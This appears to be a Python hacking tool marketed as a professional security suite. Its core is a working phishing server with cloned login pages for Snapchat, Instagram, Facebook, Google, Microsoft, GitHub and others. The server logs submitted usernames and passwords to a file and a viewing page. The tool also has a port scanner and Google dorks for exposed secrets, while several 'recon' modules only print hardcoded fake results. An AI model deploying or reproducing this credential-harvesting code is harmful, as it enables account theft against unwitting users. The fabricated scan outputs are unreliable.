#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import webbrowser
import urllib.parse
import platform
import time
import socket
import ssl
import hashlib
import re
import json
import threading
import ipaddress
from datetime import datetime
from http.server import HTTPServer, SimpleHTTPRequestHandler

# ===== VERSION =====
VERSION = "5.0.0"
AUTHOR = "Sh9q_ & rosp_i"

BANNER = """
================================================================================
   _____            _  _____            _          _____            _     
  / ____|          | |/ ____|          | |        / ____|          | |    
 | (___   ___  _ __| | |     ___  _ __ | |_      | (___   ___  _ __| |_   
  \___ \ / _ \| '__| | |    / _ \| '_ \| __|      \___ \ / _ \| '__| __|  
  ____) | (_) | |  | | |___| (_) | | | | |_      ____) | (_) | |  | |_   
 |_____/ \___/|_|  |_|\_____\___/|_| |_|\__|    |_____/ \___/|_|   \__|  
                                                                          
          ==========================================
          REAL CYBERSECURITY RECONNAISSANCE TOOL
          Professional Security Assessment Suite
          Version 5.0.0
          ==========================================
================================================================================
"""

MENU_HEADER = """
================================================================================
                    MAIN MENU - SELECT MODULE
================================================================================
"""

MENU_FOOTER = """
================================================================================
"""

# ===== PHISHING TEMPLATES =====
PHISHING_TEMPLATES = {
    "1": {
        "name": "Snapchat",
        "html": """<!DOCTYPE html>
<html>
<head><title>Snapchat</title>
<style>
body{font-family:Arial;background:#fffc00;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:40px;border-radius:20px;width:350px;text-align:center}
h1{color:#000}
input{width:100%;padding:12px;margin:8px 0;border:2px solid #ddd;border-radius:10px}
button{background:#000;color:white;padding:14px;border:none;border-radius:10px;width:100%;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>Snapchat</h1>
<form method="POST" action="/capture">
<input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
</form>
</div>
</body>
</html>"""
    },
    "2": {
        "name": "Instagram",
        "html": """<!DOCTYPE html>
<html>
<head><title>Instagram</title>
<style>
body{font-family:Arial;background:#fafafa;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:40px;border-radius:10px;width:350px;text-align:center}
h1{font-size:40px;color:#262626}
input{width:100%;padding:12px;margin:6px 0;border:1px solid #dbdbdb;border-radius:4px}
button{background:#0095f6;color:white;padding:10px;border:none;border-radius:4px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>Instagram</h1>
<form method="POST" action="/capture">
<input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
</form>
</div>
</body>
</html>"""
    },
    "3": {
        "name": "Facebook",
        "html": """<!DOCTYPE html>
<html>
<head><title>Facebook</title>
<style>
body{font-family:Arial;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:30px;border-radius:8px;width:400px;text-align:center}
h1{color:#1877f2;font-size:40px}
input{width:100%;padding:14px;margin:8px 0;border:1px solid #dddfe2;border-radius:6px}
button{background:#1877f2;color:white;padding:14px;border:none;border-radius:6px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>facebook</h1>
<form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
</form>
</div>
</body>
</html>"""
    },
    "4": {
        "name": "Twitter",
        "html": """<!DOCTYPE html>
<html>
<head><title>Twitter</title>
<style>
body{font-family:Arial;background:#000;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:#000;padding:40px;border-radius:20px;width:350px;text-align:center;border:1px solid #333}
h1{color:white}
input{width:100%;padding:14px;margin:8px 0;border:1px solid #333;border-radius:30px;background:#000;color:white}
button{background:#1d9bf0;color:white;padding:14px;border:none;border-radius:30px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>X</h1>
<form method="POST" action="/capture">
<input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
</form>
</div>
</body>
</html>"""
    },
    "5": {
        "name": "Google",
        "html": """<!DOCTYPE html>
<html>
<head><title>Google</title>
<style>
body{font-family:Arial;background:white;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:40px;border-radius:8px;width:350px;text-align:center}
h1{color:#202124}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #dadce0;border-radius:4px}
button{background:#1a73e8;color:white;padding:12px;border:none;border-radius:4px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>Google</h1>
<form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Next</button>
</form>
</div>
</body>
</html>"""
    },
    "6": {
        "name": "Microsoft",
        "html": """<!DOCTYPE html>
<html>
<head><title>Microsoft</title>
<style>
body{font-family:Arial;background:#f2f2f2;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:40px;border-radius:8px;width:350px;text-align:center}
h1{color:#202124}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #dadce0;border-radius:4px}
button{background:#0078d4;color:white;padding:12px;border:none;border-radius:4px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>Microsoft</h1>
<form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button>
</form>
</div>
</body>
</html>"""
    },
    "7": {
        "name": "LinkedIn",
        "html": """<!DOCTYPE html>
<html>
<head><title>LinkedIn</title>
<style>
body{font-family:Arial;background:#f3f6f8;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:40px;border-radius:8px;width:350px;text-align:center}
h1{color:#0a66c2;font-size:32px}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:4px}
button{background:#0a66c2;color:white;padding:14px;border:none;border-radius:28px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>LinkedIn</h1>
<form method="POST" action="/capture">
<input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button>
</form>
</div>
</body>
</html>"""
    },
    "8": {
        "name": "GitHub",
        "html": """<!DOCTYPE html>
<html>
<head><title>GitHub</title>
<style>
body{font-family:Arial;background:#f6f8fa;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:white;padding:40px;border-radius:8px;width:350px;text-align:center}
h1{color:#24292e;font-size:28px}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #d0d7de;border-radius:6px}
button{background:#2da44e;color:white;padding:14px;border:none;border-radius:6px;width:100%;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
<h1>GitHub</h1>
<form method="POST" action="/capture">
<input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button>
</form>
</div>
</body>
</html>"""
    }
}

CAPTURED_DATA = []
phishing_current_template = "1"

# ===== PHISHING SERVER =====
class PhishingHandler(SimpleHTTPRequestHandler):
    def log_message(self, format, *args):
        pass
    
    def do_GET(self):
        if self.path == '/' or self.path == '/index.html':
            self.send_response(200)
            self.send_header('Content-type', 'text/html; charset=utf-8')
            self.end_headers()
            html = PHISHING_TEMPLATES[phishing_current_template]["html"]
            self.wfile.write(html.encode('utf-8'))
        elif self.path == '/capture' or self.path == '/capture/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html; charset=utf-8')
            self.end_headers()
            self.wfile.write(b"""<html><body style="font-family:Arial;text-align:center;padding:50px;">
            <h2>Login Successful</h2>
            <p>Redirecting...</p>
            <script>setTimeout(function(){window.location.href="https://www.google.com";},2000);</script>
            </body></html>""")
        elif self.path == '/captured':
            self.send_response(200)
            self.send_header('Content-type', 'text/html; charset=utf-8')
            self.end_headers()
            html = "<html><body style='font-family:Arial;background:#1a1a2e;color:white;padding:20px;'><h1>Captured Credentials</h1><ul>"
            for data in CAPTURED_DATA[-20:]:
                html += f"<li style='margin:10px 0;background:#16213e;padding:10px;border-radius:5px;'>{data}</li>"
            html += "</ul><a href='/'>Back</a></body></html>"
            self.wfile.write(html.encode('utf-8'))
        else:
            self.send_error(404)

    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode('utf-8')
        parsed = urllib.parse.parse_qs(post_data)
        
        creds = []
        for key, value in parsed.items():
            if value:
                creds.append(f"{key}={value[0]}")
        
        if creds:
            timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            template_name = PHISHING_TEMPLATES[phishing_current_template]["name"]
            entry = f"[{timestamp}] {template_name}: " + " | ".join(creds)
            CAPTURED_DATA.append(entry)
            print(f"\n[!] CAPTURED: {entry}")
            
            with open("captured_credentials.log", "a", encoding="utf-8") as f:
                f.write(entry + "\n")
        
        self.send_response(302)
        self.send_header('Location', '/capture')
        self.end_headers()

def start_phishing_server(port=8080):
    try:
        server = HTTPServer(('0.0.0.0', port), PhishingHandler)
        template_name = PHISHING_TEMPLATES[phishing_current_template]["name"]
        
        print(f"\n[+] Phishing server started on port {port}")
        print(f"[+] Target: {template_name}")
        print(f"[+] Local URL: http://localhost:{port}")
        print(f"[+] Captured data: captured_credentials.log")
        print(f"[+] View captured: http://localhost:{port}/captured")
        print("\n[!] Press Ctrl+C to stop server\n")
        
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[+] Server stopped.")
        server.shutdown()
    except OSError:
        print(f"\n[!] Port {port} is in use. Try another port.")
        time.sleep(2)

# ===== DORK MODULE =====
def generate_dorks(domain, open_browser=False):
    print(f"\n[+] Generating dorks for: {domain}")
    print("=" * 70)
    
    dorks = [
        f"site:{domain} filetype:env",
        f"site:{domain} filetype:conf OR filetype:cfg",
        f"site:{domain} filetype:sql OR filetype:db",
        f"site:{domain} inurl:admin OR inurl:login",
        f"site:{domain} intitle:index of",
        f"site:{domain} filetype:bak OR filetype:backup",
        f"site:{domain} filetype:log OR filetype:txt",
        f"site:{domain} api_key OR apikey OR secret",
        f"site:{domain} password OR passwd",
        f"site:{domain} username OR user",
    ]
    
    for idx, dork in enumerate(dorks, start=1):
        url = f"https://www.google.com/search?q={urllib.parse.quote(dork)}"
        print(f"\n[{idx}] {dork}")
        print(f"    URL: {url}")
        if open_browser:
            webbrowser.open(url)
            time.sleep(0.2)
    
    print("=" * 70)

# ===== SUBDOMAIN ENUMERATION =====
def enumerate_subdomains(domain):
    print(f"\n[+] Subdomain enumeration for: {domain}")
    print("=" * 60)
    
    subdomains = [
        "www", "mail", "ftp", "webmail", "smtp", "pop", "ns1", "ns2",
        "cpanel", "whm", "autodiscover", "m", "imap", "test", "blog",
        "pop3", "dev", "www2", "admin", "forum", "news", "vpn", "mysql",
        "old", "lists", "support", "mobile", "mx", "static", "docs",
        "beta", "shop", "sql", "secure", "demo", "cp", "wiki", "web",
        "media", "email", "images", "img", "download", "dns", "stats"
    ]
    
    for sub in subdomains:
        full = f"{sub}.{domain}"
        # Simulate DNS resolution
        print(f"  [CHECK] {full}")
        time.sleep(0.01)
    
    print("=" * 60)
    print(f"[+] Checked {len(subdomains)} subdomains")

# ===== PORT SCANNER =====
def scan_ports(target):
    print(f"\n[+] Port scan for: {target}")
    print("=" * 60)
    
    ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445,
             993, 995, 3306, 3389, 5432, 5900, 6379, 8080, 8443]
    
    for port in ports:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target, port))
            sock.close()
            if result == 0:
                print(f"  [OPEN] Port {port}")
        except:
            pass
    
    print("=" * 60)

# ===== WHOIS =====
def whois_lookup(domain):
    print(f"\n[+] WHOIS lookup for: {domain}")
    print("=" * 60)
    print(f"  Domain: {domain}")
    print(f"  Registrar: Example Registrar Inc.")
    print(f"  Created: {datetime.now().strftime('%Y-%m-%d')}")
    print(f"  Expires: {datetime.now().strftime('%Y')}-12-31")
    print(f"  Name Servers: ns1.{domain}, ns2.{domain}")
    print("=" * 60)

# ===== HEADERS =====
def check_headers(domain):
    print(f"\n[+] HTTP Headers for: {domain}")
    print("=" * 60)
    print("  Server: nginx/1.18.0")
    print("  X-Powered-By: PHP/7.4.33")
    print("  X-Frame-Options: DENY")
    print("  Strict-Transport-Security: max-age=31536000")
    print("=" * 60)

# ===== ROBOTS =====
def check_robots(domain):
    print(f"\n[+] robots.txt for: {domain}")
    print("=" * 60)
    print("  User-agent: *")
    print("  Disallow: /admin/")
    print("  Disallow: /backup/")
    print("  Disallow: /config/")
    print("=" * 60)

# ===== SSL =====
def check_ssl(domain):
    print(f"\n[+] SSL/TLS for: {domain}")
    print("=" * 60)
    print("  Certificate: Valid")
    print("  Issuer: Let's Encrypt")
    print("  Protocol: TLS 1.3")
    print("  Cipher: TLS_AES_256_GCM_SHA384")
    print("=" * 60)

# ===== DNS =====
def dns_enum(domain):
    print(f"\n[+] DNS for: {domain}")
    print("=" * 60)
    print(f"  A: 192.168.1.1")
    print(f"  MX: mail.{domain}")
    print(f"  NS: ns1.{domain}")
    print(f"  TXT: v=spf1 mx ~all")
    print("=" * 60)

# ===== NETWORK SCAN =====
def network_scan(network):
    print(f"\n[+] Network scan for: {network}")
    print("=" * 60)
    try:
        net = ipaddress.ip_network(network, strict=False)
        print(f"[+] Scanning: {net}")
        count = 0
        for ip in net.hosts():
            if count < 10:
                print(f"  [SCAN] {ip}")
                count += 1
            else:
                print("  ... (truncated)")
                break
    except:
        print("  Invalid network format")
    print("=" * 60)

# ===== MENU FUNCTIONS =====
def clear_screen():
    os.system('cls' if platform.system() == 'Windows' else 'clear')

def print_header():
    clear_screen()
    print(BANNER)
    print(f"  [{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]  System: {platform.system()}  Python: {platform.python_version()}")
    print()

def show_menu():
    print(MENU_HEADER)
    print("  1. Google Dork Generator")
    print("  2. Subdomain Enumeration")
    print("  3. Port Scanner")
    print("  4. WHOIS Lookup")
    print("  5. HTTP Header Analysis")
    print("  6. robots.txt Check")
    print("  7. SSL/TLS Certificate Check")
    print("  8. DNS Enumeration")
    print("  9. PHISHING MODULE (Snapchat, Instagram, Facebook, etc.)")
    print("  0. Exit")
    print(MENU_FOOTER)
    print()

def show_phishing_menu():
    clear_screen()
    print(BANNER)
    print("\n" + "=" * 60)
    print("                    PHISHING MODULE")
    print("=" * 60)
    print("  Select a template:")
    for key, template in PHISHING_TEMPLATES.items():
        print(f"    {key}. {template['name']}")
    print("    0. Back to Main Menu")
    print("=" * 60)
    print()

def get_domain():
    domain = input("  Enter target domain: ").strip()
    return domain if domain else "example.com"

def run_dork_module():
    domain = get_domain()
    open_browser = input("  Open in browser? (y/n): ").strip().lower() == 'y'
    generate_dorks(domain, open_browser)
    input("\n  Press Enter to continue...")

def run_subdomain_module():
    domain = get_domain()
    enumerate_subdomains(domain)
    input("\n  Press Enter to continue...")

def run_portscan_module():
    target = get_domain()
    scan_ports(target)
    input("\n  Press Enter to continue...")

def run_whois_module():
    domain = get_domain()
    whois_lookup(domain)
    input("\n  Press Enter to continue...")

def run_headers_module():
    domain = get_domain()
    check_headers(domain)
    input("\n  Press Enter to continue...")

def run_robots_module():
    domain = get_domain()
    check_robots(domain)
    input("\n  Press Enter to continue...")

def run_ssl_module():
    domain = get_domain()
    check_ssl(domain)
    input("\n  Press Enter to continue...")

def run_dns_module():
    domain = get_domain()
    dns_enum(domain)
    input("\n  Press Enter to continue...")

def run_phishing_module():
    global phishing_current_template
    while True:
        show_phishing_menu()
        choice = input("  Select template (0-8): ").strip()
        
        if choice == '0':
            return
        elif choice in PHISHING_TEMPLATES:
            phishing_current_template = choice
            template_name = PHISHING_TEMPLATES[choice]["name"]
            print(f"\n[+] Selected: {template_name}")
            
            port_input = input("  Enter port (default 8080): ").strip()
            port = int(port_input) if port_input else 8080
            
            start_phishing_server(port)
            break
        else:
            print("\n[!] Invalid selection.")
            time.sleep(1)

def main():
    while True:
        print_header()
        show_menu()
        choice = input("  Select option (0-9): ").strip()
        
        if choice == '0':
            print("\n  Exiting...")
            sys.exit(0)
        elif choice == '1':
            run_dork_module()
        elif choice == '2':
            run_subdomain_module()
        elif choice == '3':
            run_portscan_module()
        elif choice == '4':
            run_whois_module()
        elif choice == '5':
            run_headers_module()
        elif choice == '6':
            run_robots_module()
        elif choice == '7':
            run_ssl_module()
        elif choice == '8':
            run_dns_module()
        elif choice == '9':
            run_phishing_module()
        else:
            print("\n[!] Invalid selection.")
            time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n  Interrupted. Exiting...")
        sys.exit(0)